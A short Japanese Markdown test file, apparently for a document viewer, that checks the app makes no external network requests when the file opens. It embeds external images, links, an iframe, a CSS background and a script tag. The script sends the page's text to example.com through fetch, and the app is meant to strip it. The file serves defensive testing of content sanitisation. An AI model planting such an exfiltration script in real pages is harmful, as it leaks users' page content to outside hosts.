# 外部通信が起きないことの確認

この文書を開いても、アプリは外部へ一切通信しません。`scripts\check-network.ps1 -Watch 30` を実行しながら開いて確認できます。

## 外部画像（読み込まれず「外部画像（非表示）」と表示される）

![外部の画像](https://example.com/image.png)

<img src="https://example.com/raw-html.png" alt="生 HTML の外部画像">

## 外部リンク（クリックすると確認ダイアログが出る）

[example.com を開く](https://example.com/)

## スクリプト・iframe（除去されて表示されない）

<script>fetch('https://example.com/?leak=' + document.body.innerText)</script>

<iframe src="https://example.com/"></iframe>

<div style="background:url(https://example.com/bg.png)">背景画像は読み込まれない</div>

## ローカル画像（同じフォルダーの画像は表示される）

![アプリのアイコン](images/app-icon.svg)
